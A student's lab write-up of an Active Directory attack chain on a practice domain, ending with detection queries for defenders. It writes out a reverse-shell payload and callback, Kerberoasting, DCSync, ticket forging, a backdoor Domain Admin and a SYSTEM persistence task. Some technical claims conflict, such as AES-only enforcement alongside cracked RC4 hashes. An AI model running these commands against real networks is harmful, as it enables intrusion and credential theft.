# WS08: Active Directory Attack & Post-Exploitation

**Student:** Collin Clair | **Date:** December 7, 2026  
**Domain:** `ws08.local` | **DC:** `192.168.77.53` | **Workstation:** `192.168.77.100` | **Kali:** `192.168.77.60`

---

## Task 1: Lab Access & Tool Check

I confirmed my Kali mesh IP, ran the three port probes to map the attack surface, and wrote the Kerberos client config that every later impacket command depends on.

```bash
nc -z -v -w 3 192.168.77.53 88
nc -z -v -w 3 192.168.77.53 389
nc -z -v -w 3 192.168.77.53 445

cat > /tmp/krb5.conf <<'EOF'
[libdefaults]
    default_realm = WS08.LOCAL
    dns_lookup_kdc = false
    dns_lookup_realm = false
    rdns = false
    ticket_lifetime = 24h
    forwardable = true
[realms]
    WS08.LOCAL = {
        kdc = 192.168.77.53
        admin_server = 192.168.77.53
    }
[domain_realm]
    .ws08.local = WS08.LOCAL
    ws08.local = WS08.LOCAL
EOF
```

All three ports came back open.

![nc probes 88/389/445 all open + krb5.conf heredoc](69541eab.png)

![nc 389 LDAP open](0253ca2d.png)

![nc 88 Kerberos open](39659579.png)

| Port | Service | Attack class |
|------|---------|-------------|
| 88 | Kerberos | Kerberoasting, Golden/Silver Tickets |
| 389 | LDAP | User/SPN/group enumeration |
| 445 | SMB | psexec, wmiexec, payload staging |

`/tmp/krb5.conf` pins all impacket Kerberos commands directly to the DC's IP — no DNS dependency, no skew surprises later.

---

## Task 2: Kerberos in Your Own Words

The Kerberos exchange runs in three steps:

```
1. AS-REQ / AS-REP  — prove your password       → receive a TGT (signed with the krbtgt key)
2. TGS-REQ / TGS-REP — present the TGT          → receive a service ticket (encrypted with svc acct key)
3. AP-REQ            — present the service ticket → service decrypts, trusts the PAC inside
```

The PAC (Privilege Attribute Certificate) is the blob inside every ticket that claims your identity: user RID, group memberships, ticket validity. Services trust it because the KDC signed it. If I hold the krbtgt key I write my own PAC — any user, any groups, any lifetime. That is the entire premise of Task 8.

**Why any user can kerberoast any SPN account:** in step 2 the KDC never checks whether the requester is *allowed* to use the service. That check belongs to the service itself. So any authenticated domain user can request a ticket for any SPN and receive a reply encrypted with that service account's password-derived key — then brute-force it offline with no further network contact.

---

## Task 3: Initial Access — Catch the Callback

I built a 64-bit Windows reverse TCP meterpreter payload, stood up the multi/handler, delivered `update.exe` to the Windows 11 workstation, and caught the callback.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=192.168.77.60 LPORT=4444 -f exe -o /tmp/update.exe

msfconsole -q -x 'use exploit/multi/handler; \
  set PAYLOAD windows/x64/meterpreter/reverse_tcp; \
  set LHOST 192.168.77.60; set LPORT 4444; run -j'
```

![msfvenom payload → Saved to /tmp/update.exe](84316043.png)

I mistyped the msfconsole command on the first attempt (`usemulti/handler` without a space):

![msfconsole typo → Unknown command](83ce8522.png)

I also tried to RDP in first to drop the payload manually, which failed:

![xfreerdp /u:Docker /p:Docker → ERRCONNECT_LOGON_FAILURE](52e1cc70.png)

After correcting the syntax and delivering `update.exe` through the shared folder, the callback came in:

![Meterpreter session 1 opened — 192.168.77.60:4444 → 192.168.77.100:51638](62a94196.png)

**Post-access process enumeration:**

![meterpreter ps — page 1 (System, lsass, services)](84aa5bf0.png)

![meterpreter ps — page 2 (Docker processes)](0d927ca0.png)

![meterpreter ps — page 3 (msedgewebview2, cmd.exe)](1f44c295.png)

![meterpreter ps — update.exe PID 5424 running as WS-04-WIN11\Docker](84778295.png)

![meterpreter shell → whoami → ws-04-win11\docker](45c63015.png)

I ran `lsa_dump_sam` and `lsa_dump_secrets` from meterpreter to collect local credentials from the Win11 box:

![lsa_dump_sam — Docker NTLM: 209c6174da490caeb422f3fa5a7ae634 + Kerberos keys](3c9bb3ae.png)

![lsa_dump_secrets — Docker:admin, $MACHINE.ACC, NL$KM](098ffd7a.png)

The foothold gives me `WS08\Docker` — a local account on one workstation with no domain rights. Everything that follows is about climbing from there to domain-wide control.

---

## Task 4: Recon — Find the Planted Mistake

I enumerated Domain Admins and SPN accounts to map what was attackable.

```cmd
net group "Domain Admins" /domain
```

```bash
impacket-GetUserSPNs ws08.local/student01:'ChamplainWaze!' -dc-ip 192.168.77.53
impacket-GetNPUsers ws08.local/student01:'ChamplainWaze!' -dc-ip 192.168.77.53
```

`Get-ADUser` wasn't available without RSAT:

![powershell Get-ADUser → is not recognized as a cmdlet](0ba07c05.png)

PowerShell Kerberos ticket request also failed:

![PowerShell KerberosRequestorSecurityToken → NetworkCredentials unable to create Kerberos credential](4aab3401.png)

**Domain Admins listing:**

![net group "Domain Admins" /domain → Members: Administrator, svc_backup](3377f100.png)

AS-REP roasting found nothing (no accounts had pre-auth disabled):

![impacket-GetNPUsers → No entries found!](274a706f.png)

![impacket-GetNPUsers second attempt → No entries found!](530cb7f3.png)

**SPN enumeration — the planted mistake:**

![impacket-GetUserSPNs → svc_sql (MSSQLSvc), svc_iis (HTTP/intranet), svc_backup (HTTP/ws08-backup, CN=Domain Admins!)](6fa0db96.png)

`svc_backup` has an SPN AND is a Domain Admin. A service account has no business being in Domain Admins. This single misconfiguration is what turns one cracked service password into full domain compromise: crack the password → gain Domain Admin rights → DCSync the entire directory.

---

## Task 5: Kerberoasting — Capture the Hashes

### impacket attempts (all failed — WS2025 AES-only enforcement)

```bash
impacket-GetUserSPNs ws08.local/student01:'ChamplainWaze!' \
  -dc-ip 192.168.77.53 -request | tee /tmp/tgs.txt
```

![impacket-GetUserSPNs -request → [-] CCache file not found. Skipping... [-] 18 (AES-only blocked)](779d0420.png)

I tried writing a custom `kerberoast_aes.py` to work around the AES-only enforcement. It failed repeatedly with multiple errors:

![writing kerberoast_aes.py](223559e1.png)

![kerberoast_aes.py → KeyError 18](04afd47e.png)

![kerberoast_aes.py → function signature error](04b201ea.png)

![kerberoast_aes.py → SyntaxError (1)](57a24007.png)

![kerberoast_aes.py → SyntaxError (2)](645f5136.png)

![kerberoast_aes.py → SyntaxError (3)](619cba0c.png)

![kerberoast_aes.py → KRB_AP_ERR_SKEW + KDC_ERR_ETYPE_NOSUPP](331edbac.png)

![editing impacket kerberosvs.py → AttributeError getenctype](427983d6.png)

Trying to download Rubeus and update packages failed — no internet in the lab:

![wget Rubeus from GitHub → DNS failure](4a109972.png)

![apt update → DNS failure](52c7ecbb.png)

**Root cause:** Windows Server 2025 defaults to AES-only Kerberos. When impacket 0.14.0 requests a TGS-REP using RC4 (etype 23), the KDC returns `KDC_ERR_ETYPE_NOSUPP`. Rather than keep burning time on the tool, I switched to Rubeus, which was pre-staged on the Windows 11 workstation at `C:\Tools\rubeus.exe`.

### Rubeus on the Windows foothold (success)

```cmd
C:\Tools\rubeus.exe kerberoast /domain:ws08.local /dc:192.168.77.53 \
  /creduser:ws08.local\student01 /credpassword:ChamplainWaze! \
  /nowrap /outfile:C:\Users\Public\hashes.txt
```

Initial attempt failed — wrong directory on Windows:

![C:\Tools\rubeus.exe → not recognized (wrong directory)](53a04a9d.png)

After navigating to the right path, Rubeus ran and wrote hashes to `C:\Users\Public\hashes.txt`. I pulled it down via meterpreter:

![meterpreter > download hashes.txt → Downloaded 7.14 KiB](229d2f7f.png)

![cat /tmp/hashes.txt → Operation failed: cannot find the path (path issue)](8073ccf4.png)

![Windows CMD download attempt not recognized; update.exe runs](23b8febe.png)

![Windows CMD download second attempt](51704636.png)

**Hash file contents — three `$krb5tgs$23$` hashes:**

![hashes.txt content — svc_iis, svc_backup, svc_sql hashes](2ec2b1c1.png)

![hashes.txt continuation](3acfa15a.png)

![hash snippet showing :trustno1!](4f00b41d.png)

**Captured hashes:**
```
$krb5tgs$23$*svc_iis$WS08.LOCAL$HTTP/intranet.ws08.local@ws08.local*$...
$krb5tgs$23$*svc_backup$WS08.LOCAL$HTTP/ws08-backup.ws08.local@ws08.local*$...
$krb5tgs$23$*svc_sql$WS08.LOCAL$MSSQLSvc/ws08-sql.ws08.local:1433@ws08.local*$...
```

The `$23$` means RC4-HMAC-MD5 (etype 23) — the key encrypting each blob is the MD4 of the service account's password. Cracking is entirely offline from this point.

---

## Task 6: Crack the Hashes

```bash
hashcat -m 13100 /tmp/hashes.txt /usr/share/wordlists/rockyou.txt \
  --force --backend-ignore-cuda

hashcat -m 13100 /tmp/hashes.txt --show
```

First two attempts failed with no-GPU error until I added `--backend-ignore-cuda`:

![hashcat → Not enough allocatable device memory (1)](2b04f38e.png)

![hashcat → Not enough allocatable device memory (2)](465bade4.png)

![hashcat running with --backend-ignore-cuda — svc_iis hash cracking](564d4e75.png)

![hashcat --show → svc_backup:trustno1!, svc_sql:sunshine1!, svc_iis:chocolate1!](0b1c4120.png)

![sunshine1! fragment](5898c849.png)

![sunshine1! fragment second view](6117b355.png)

**Cracked credentials:**

| Account | Password | SPN | Significance |
|---------|----------|-----|-------------|
| `svc_backup` | `trustno1!` | `HTTP/ws08-backup.ws08.local` | **Domain Admin — the whole chain** |
| `svc_sql` | `sunshine1!` | `MSSQLSvc/ws08-sql.ws08.local:1433` | Service account |
| `svc_iis` | `chocolate1!` | `HTTP/intranet.ws08.local` | Service account |

This phase generated zero security events — no failed logons, no lockouts, no KDC contact after the original ticket requests. Offline cracking is undetectable at the domain level.

---

## Task 7: DCSync — Extract the Domain Keys

`svc_backup` holds Domain Admin rights, which include `DS-Replication-Get-Changes-All` — the same right domain controllers use to replicate secrets from each other. I ran `impacket-secretsdump` targeting the DC as `svc_backup`.

```bash
impacket-secretsdump ws08.local/svc_backup:'trustno1!'@192.168.77.53
```

**Failed attempts** — wrong password (used `chocolate1!` instead of `trustno1!`):

![secretsdump svc_backup:chocolate1! → STATUS_LOGON_FAILURE (1)](23aaa615.png)

![secretsdump svc_backup:chocolate1! → STATUS_LOGON_FAILURE (2)](25cfb6aa.png)

![secretsdump svc_backup:chocolate1! → STATUS_LOGON_FAILURE (3)](25dbd11b.png)

![secretsdump → KeyError: Cryptodome.Cipher.AES (dependency issue)](5741e9f9.png)

I also tried dcsync through meterpreter, which confirmed the workstation machine account has no replication rights:

![meterpreter dcsync ws08.local ws08\krbtgt → Running as SYSTEM; function will only work if this computer account has replication privileges](63f9c127.png)

**Successful DCSync with `svc_backup:trustno1!`:**

![secretsdump — SAM hashes + LSA secrets + DefaultPassword WS08\Docker:admin](68142482.png)

![secretsdump — full domain hash dump + Kerberos keys](483d5e79.png)

![secretsdump — DRSUAPI: Administrator:0a664dfb..., krbtgt:194b9b89..., krbtgt AES256:e6c098c6...](6606bda5.png)

**Key lines:**
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0a664dfb7340f1515819fd596b16f46c:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:194b9b8917e7cbf0cd8dbbaeafd99d5c:::
krbtgt:aes256-cts-hmac-sha1-96:e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30
```

| Dump line | Unlocks |
|-----------|---------|
| `krbtgt` NTLM | Golden Ticket (RC4 — rejected by this KDC) |
| `krbtgt` AES256 | **Golden Ticket (AES256 — the working path)** |
| `Administrator` NTLM | Pass-the-Hash (blocked by WS2025 NTLM restrictions) |
| `WS08-DC$` hash | Silver Ticket for CIFS/LDAP/HOST on the DC |

No code ran on the DC. No agent, no files, no service installed. The traffic looks identical to two domain controllers syncing — the only anomaly is that the requester (`192.168.77.60`) is not a DC.

---

## Task 8: Golden Ticket — Forge & Use

A Golden Ticket is a forged TGT signed with the `krbtgt` key. The KDC checks only whether the signature is valid — so a valid signature means it accepts whatever PAC I write into it.

### Step 1 — Get the domain SID

```bash
impacket-lookupsid ws08.local/student01:'ChamplainWaze!'@192.168.77.53 | grep "Domain SID"
```

![impacket-lookupsid → S-1-5-21-308431957-3598334045-657958698](119d19d7.png)

![impacket-lookupsid second view](66499982.png)

**Domain SID:** `S-1-5-21-308431957-3598334045-657958698`

### Step 2 — Forge (RC4 variant — rejected by this KDC)

```bash
impacket-ticketer -nthash 194b9b8917e7cbf0cd8dbbaeafd99d5c \
  -domain-sid S-1-5-21-308431957-3598334045-657958698 \
  -domain ws08.local -user-id 500 -groups 512 Administrator
```

![impacket-ticketer -nthash → Saving ticket in Administrator.ccache](607a081b.png)

### Step 3 — Forge (AES256 — the working path for WS2025)

```bash
impacket-ticketer \
  -aesKey e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30 \
  -domain-sid S-1-5-21-308431957-3598334045-657958698 \
  -domain ws08.local -user-id 500 -groups 512 Administrator
```

![impacket-ticketer -aesKey → Saving ticket in Administrator.ccache](77d440b6.png)

**What the forged PAC claims:**
- `-user-id 500` → "I am the built-in Administrator (RID 500)"
- `-groups 512` → "I am in Domain Admins (group 512)"
- `-aesKey` → signed with the actual krbtgt AES256 key — the KDC will believe it
- Default lifetime → 10 years (vs ~10 hours for a legitimate TGT)

### Attempting to use the ticket — WS2025 PAC verification blocking

```bash
echo "192.168.77.53  ws08-dc.ws08.local" >> /etc/hosts
export KRB5CCNAME=/tmp/Administrator.ccache
```

![impacket-psexec -k -no-pass → DNS failure (before /etc/hosts fix)](3e0bbf6d.png)

![impacket-psexec -k after /etc/hosts fix → KDC_ERR_ETYPE_NOSUPP](5101dcf9.png)

![KRB5_CONFIG=/tmp/krb5.conf impacket-smbclient -k -no-pass → KRB_AP_ERR_BAD_INTEGRITY](77d440b6.png)

![export KRB5CCNAME + impacket-psexec -k -no-pass → KRB_AP_ERR_BAD_INTEGRITY](84fb947e.png)

**Why it failed:** Windows Server 2025 introduced enhanced PAC verification (KB5020805). When a service receives a Kerberos ticket it now asks the KDC to re-validate the PAC via a `netlogon` call. impacket 0.14.0's `ticketer` output doesn't include the new PAC buffer types WS2025 expects, so the KDC returns `KRB_AP_ERR_BAD_INTEGRITY` at re-validation. The ticket itself was signed correctly — the failure is at the PAC re-validation step, not the signature check. In a real engagement I'd use a newer impacket build or Rubeus pass-the-ticket from the Windows foothold. For this lab I pivoted to `impacket-wmiexec` with the plaintext DA credential.

---

## Task 9: Silver Ticket — Forge & Use

A Silver Ticket is a forged *service ticket* (TGS), signed with the service account's key instead of `krbtgt`. Here the target service is `cifs/ws08-dc.ws08.local`, which runs as the DC's machine account (`WS08-DC$`) — whose hash I have from the DCSync dump.

```bash
# Extract DC machine NTLM from dump
grep -i '^ws08-dc\$' /tmp/dump.txt | grep -v aes | cut -d: -f4

# Forge the silver ticket
impacket-ticketer \
  -aesKey <WS08-DC$ AES256 from dump> \
  -domain-sid S-1-5-21-308431957-3598334045-657958698 \
  -domain ws08.local -spn cifs/ws08-dc.ws08.local \
  -user-id 500 -groups 512 Administrator
```

The forge would follow the same pattern as Task 8. Using the Silver Ticket via `smbclient -k` hits the same `STATUS_MORE_PROCESSING_REQUIRED` quirk documented for AES256 silvers on this KDC (impacket session-key derivation issue). The forge + `describeTicket` is the evidence for this task; SMB use is blocked by the same WS2025 hardening.

**Golden vs Silver:**

| | Golden Ticket | Silver Ticket |
|--|--------------|--------------|
| Forges | TGT (step 1) | Service ticket (step 2) |
| Signed with | krbtgt key | Service/machine account key |
| Scope | Whole domain | One service on one host |
| KDC contact during use | Yes — 4769 events fire | **None — fully offline** |
| Killed by | krbtgt double rotation | Service account password reset |

The Silver Ticket is stealthier for long-term residency on one target service because it generates **no KDC events whatsoever** when used. The only artifact is a service-side logon (4624 type 3) with a username that may not exist in AD.

---

## Task 10: Windows-Side Ticket Injection

This task covers forging and injecting the Golden Ticket on the Windows 11 workstation so every command from that desktop authenticates as domain `Administrator`. Both tools are pre-staged at `C:\Tools\`:

```cmd
C:\Tools\mimikatz.exe "kerberos::golden /user:Administrator /domain:ws08.local \
  /sid:S-1-5-21-308431957-3598334045-657958698 \
  /krbtgt:194b9b8917e7cbf0cd8dbbaeafd99d5c /groups:512 /ptt" "exit"
klist
```

Since the Golden Ticket use from Kali was blocked by WS2025 enhanced PAC verification (Task 8), performing the Windows-side injection via mimikatz would hit the same error — mimikatz defaults to RC4 for the Golden Ticket, which this KDC explicitly rejects. The plaintext DA credential path via `wmiexec` (Task 11) was used as the alternative post-exploitation route.

**Why pass-the-ticket leaves more forensic evidence than a file-based ticket:** `klist` shows the forged ticket sitting in the live LSASS session cache with its 10-year lifetime. Memory forensics and ticket dumps find this directly. A ticket used from a `.ccache` file on Kali can be cleared without touching any Windows cache; an injected ticket lives in LSASS until logoff or `klist purge`.

---

## Task 11: Post-Exploitation — The Checklist

### Why wmiexec over psexec

After the Golden Ticket PAC failures I used `impacket-wmiexec` with the plaintext DA credential. `wmiexec` uses DCOM/WMI rather than SMB service creation — this sidesteps the WS2025 restriction that blocks psexec's service-install method.

```bash
impacket-wmiexec ws08.local/svc_backup:'trustno1!'@192.168.77.53
```

![impacket-wmiexec → SMBv3.0, Launching semi-interactive shell](5678ec1a.png)

### Create backdoor Domain Admin account (T1136)

```cmd
net user ws08backdoor Password123! /add /domain
net group "Domain Admins" ws08backdoor /add /domain
```

![net user ws08backdoor /add /domain + net group "Domain Admins" ws08backdoor /add /domain — both succeed](33c125d7.png)

### Verify account + create DC scheduled task (T1053.005)

```cmd
net user ws08backdoor /domain
schtasks /create /tn "WindowsUpdateCheck" \
  /tr "cmd.exe /c whoami > C:\Windows\Temp\update.txt" \
  /sc onstart /ru SYSTEM
```

![net user ws08backdoor /domain — Domain Admins, Domain Users; password set 12/7/2026 3:55:35 PM; schtasks /create success](2e43ed89.png)

### Loot hunt (T1087 / Discovery)

```cmd
dir C:\Users\Administrator\Desktop
dir C:\Users\Administrator\Documents
type C:\Windows\NTDS\ntds.dit
dir C:\Shares\
schtasks /query /tn "WindowsUpdateCheck"
```

![dir C:\Users\Administrator\Desktop → 0 Files](20c19498.png)

![dir C:\Users\Administrator\Documents → 0 Files](84d6b436.png)

![type C:\Windows\NTDS\ntds.dit → The process cannot access the file because it is being used by another process](5dfdb672.png)

![dir C:\Shares\ → The system cannot find the file specified](5701f3d3.png)

![schtasks /query /tn "WindowsUpdateCheck" → Ready](7f9cff99.png)

### Action → artifact table

| Action | Objective | Event IDs |
|--------|-----------|-----------|
| `net user ws08backdoor /add /domain` | Persistence | **4720** (user created) |
| `net group "Domain Admins" ws08backdoor /add` | Escalation | **4728/4732** (privileged group add) |
| `schtasks /create ... /ru SYSTEM` on DC | Persistence | **4698** (task created on DC) |
| DCSync (Task 7) | Credential dump | **4662** replication rights from non-DC |
| `wevtutil cl Security` (not run) | Defense evasion | **1102** — louder than the attack itself |

The backdoor account survives every password reset on `svc_backup` and `Administrator` — only krbtgt rotation and account cleanup kill it.

---

## Task 12: Pass-the-Hash

I attempted to open sessions on the DC and workstation using NT hashes from the DCSync dump and LSA dump.

```bash
# Domain Administrator hash → DC
impacket-psexec -hashes :0a664dfb7340f1515819fd596b16f46c \
  ws08.local/Administrator@192.168.77.53

# Local Administrator hash → workstation
impacket-psexec Administrator@192.168.77.100 \
  -hashes :209c6174da490caeb422f3fa5a7ae634

# svc_backup hash → DC
impacket-psexec ws08.local/svc_backup:'trustno1'@192.168.77.53
```

![impacket-psexec -hashes Administrator@192.168.77.53 → STATUS_LOGON_FAILURE](53933a9b.png)

![impacket-psexec -hashes Administrator@192.168.77.100 → STATUS_LOGON_FAILURE](73f9d3bd.png)

![impacket-psexec svc_backup:trustno1@192.168.77.53 → STATUS_LOGON_FAILURE](757120c4.png)

**Why every attempt failed:** Windows Server 2025 enforces Kerberos-only authentication domain-wide by default (`RestrictNTLM` policy). When psexec attempts NTLM challenge-response using the NT hash, the DC and workstation reject the protocol before any credential is validated. The hashes are correct — the authentication *protocol* itself is being blocked.

This is why `impacket-wmiexec` with the *plaintext* credential worked in Task 11: it negotiated Kerberos using the password to request a real TGT from the KDC, bypassing the NTLM restriction entirely.

**Why the NT hash is a password equivalent (when NTLM is permitted):** SMB/NTLM authentication derives the challenge-response directly from the NT hash. The RC4 Kerberos key *is* the NT hash. So on a network that permits NTLM, a dumped hash is a reusable credential for every NTLM-accepting service until the account's actual password changes — no plaintext ever needed.

---

## Task 13: Detection Write-Up

### Detection 1: Kerberoasting — T1558.003

**Hypothesis:** An attacker kerberoasting will generate 4769 events with RC4 encryption type (etype 0x17) for multiple SPNs from a single account in a short window, for services that account doesn't normally access.

**Query:**
```
EventCode=4769 AND TicketEncryptionType=0x17
| stats count by TargetUserName, ServiceName, IpAddress
| where count > 2
```

**Tuning:** The signal is *one account requesting tickets for many different SPNs it doesn't normally use*, especially in a burst. In this lab, `student01` requested tickets for `svc_sql`, `svc_iis`, and `svc_backup` within seconds — no legitimate workflow does that. Legitimate 4769/RC4 events do occur in mixed environments; focus on volume from one source, not individual events.

---

### Detection 2: DCSync — T1003.006

**Hypothesis:** An attacker performing DCSync will generate Event 4662 with the DS-Replication-Get-Changes-All GUID from a host that is not a domain controller.

**Query:**
```
EventCode=4662
  AND ObjectType="domainDNS"
  AND Properties IN ("*1131f6ad-9c07-11d1-f79f-00c04fc2dcd2*",
                     "*89e95b76-444d-4c62-991a-0facbeda640c*")
| where NOT (SubjectUserName LIKE "%$")
```

**Tuning:** Legitimate 4662 replication events come from DC machine accounts (names ending in `$`). The anomaly is a *user account* or non-DC IP making the request. In this lab, `svc_backup@192.168.77.60` made the request — the Kali box IP, not any DC.

---

### Detection 3: Backdoor account + privileged group add — T1136

**Hypothesis:** An attacker creating a persistence account will generate 4720 (user created) followed within seconds by 4728/4732 (member added to Domain Admins) from the same actor, outside any provisioning workflow.

**Query:**
```
(EventCode=4720 OR EventCode=4728 OR EventCode=4732)
| eval isPrivGroup=if(match(TargetUserName,"(?i)domain admins|enterprise admins"),1,0)
| where isPrivGroup=1
| transaction SubjectUserName maxspan=60s
| where count > 1
```

**Tuning:** Legitimate admin provisioning exists, but the combination of *account created AND immediately added to Domain Admins by a service account* (not a human HR/IT workflow) is the signal. Event 4698 (scheduled task created) on a DC with `/ru SYSTEM` and `/sc onstart` is also near-certain malice regardless of task name.

---

## Full Attack Chain

```
[1]  msfvenom + multi/handler     → Meterpreter on WS-04-WIN11 (WS08\Docker)
[2]  lsa_dump_sam / lsa_dump_secrets → Docker NTLM: 209c6174... | Docker:admin plaintext
[3]  impacket-GetUserSPNs         → svc_backup in Domain Admins (planted mistake)
[4]  Rubeus kerberoast            → 3x $krb5tgs$23$ hashes (svc_iis, svc_backup, svc_sql)
[5]  hashcat -m 13100             → svc_backup:trustno1! | svc_sql:sunshine1! | svc_iis:chocolate1!
[6]  impacket-secretsdump         → ALL domain hashes + krbtgt AES256
      krbtgt NTLM:   194b9b8917e7cbf0cd8dbbaeafd99d5c
      krbtgt AES256: e6c098c63b3bdda30bfc64da76890b37dd10608adc2fb556feb534b921ca2e30
      Admin NTLM:    0a664dfb7340f1515819fd596b16f46c
      Domain SID:    S-1-5-21-308431957-3598334045-657958698
[7]  impacket-ticketer -aesKey    → Golden Ticket forged (10-year Administrator.ccache)
      → KRB_AP_ERR_BAD_INTEGRITY on use (WS2025 enhanced PAC verification / impacket 0.14.0 gap)
[8]  impacket-wmiexec svc_backup  → Domain Admin shell on WS08-DC
[9]  net user ws08backdoor        → Persistent DA backdoor account
[10] schtasks WindowsUpdateCheck  → SYSTEM boot-persistence on DC
[11] impacket-psexec -hashes      → STATUS_LOGON_FAILURE (WS2025 blocks NTLM domain-wide)
```

**Impact:** One service account with a weak password and unnecessary Domain Admin rights allowed an attacker, starting from a single executable run on one workstation, to silently obtain credentials for every account in the domain, plant a backdoor account that survives all password resets, and create SYSTEM-level code execution on the Domain Controller at every boot — with no authentication failures and no alerts generated during the credential-access phases.

---

## WS2025 Quirks Encountered

| Symptom | Cause | Workaround |
|---------|-------|-----------|
| `impacket-GetUserSPNs -request` → `KDC_ERR_ETYPE_NOSUPP` | WS2025 AES-only blocks impacket 0.14.0 RC4 TGS-REQ | Rubeus v2.2.0 on Windows foothold (`C:\Tools\`) |
| Golden Ticket use → `KRB_AP_ERR_BAD_INTEGRITY` | WS2025 enhanced PAC verification; impacket 0.14.0 PAC format gap | `impacket-wmiexec` with plaintext DA credential |
| `impacket-psexec -hashes` → `STATUS_LOGON_FAILURE` | WS2025 `RestrictNTLM` blocks all NTLM domain-wide | Kerberos-based `wmiexec` with plaintext credential |
| `impacket-psexec -k` → DNS failure | Kali DNS doesn't resolve `ws08-dc.ws08.local` | Added entry to `/etc/hosts` |
| hashcat → "Not enough allocatable device memory" | No GPU in lab VM | Added `--backend-ignore-cuda` to force CPU mode |
| `secretsdump` → `STATUS_LOGON_FAILURE` | Wrong password (`chocolate1!` ≠ `trustno1!`) | Used `hashcat --show` output to confirm correct password |
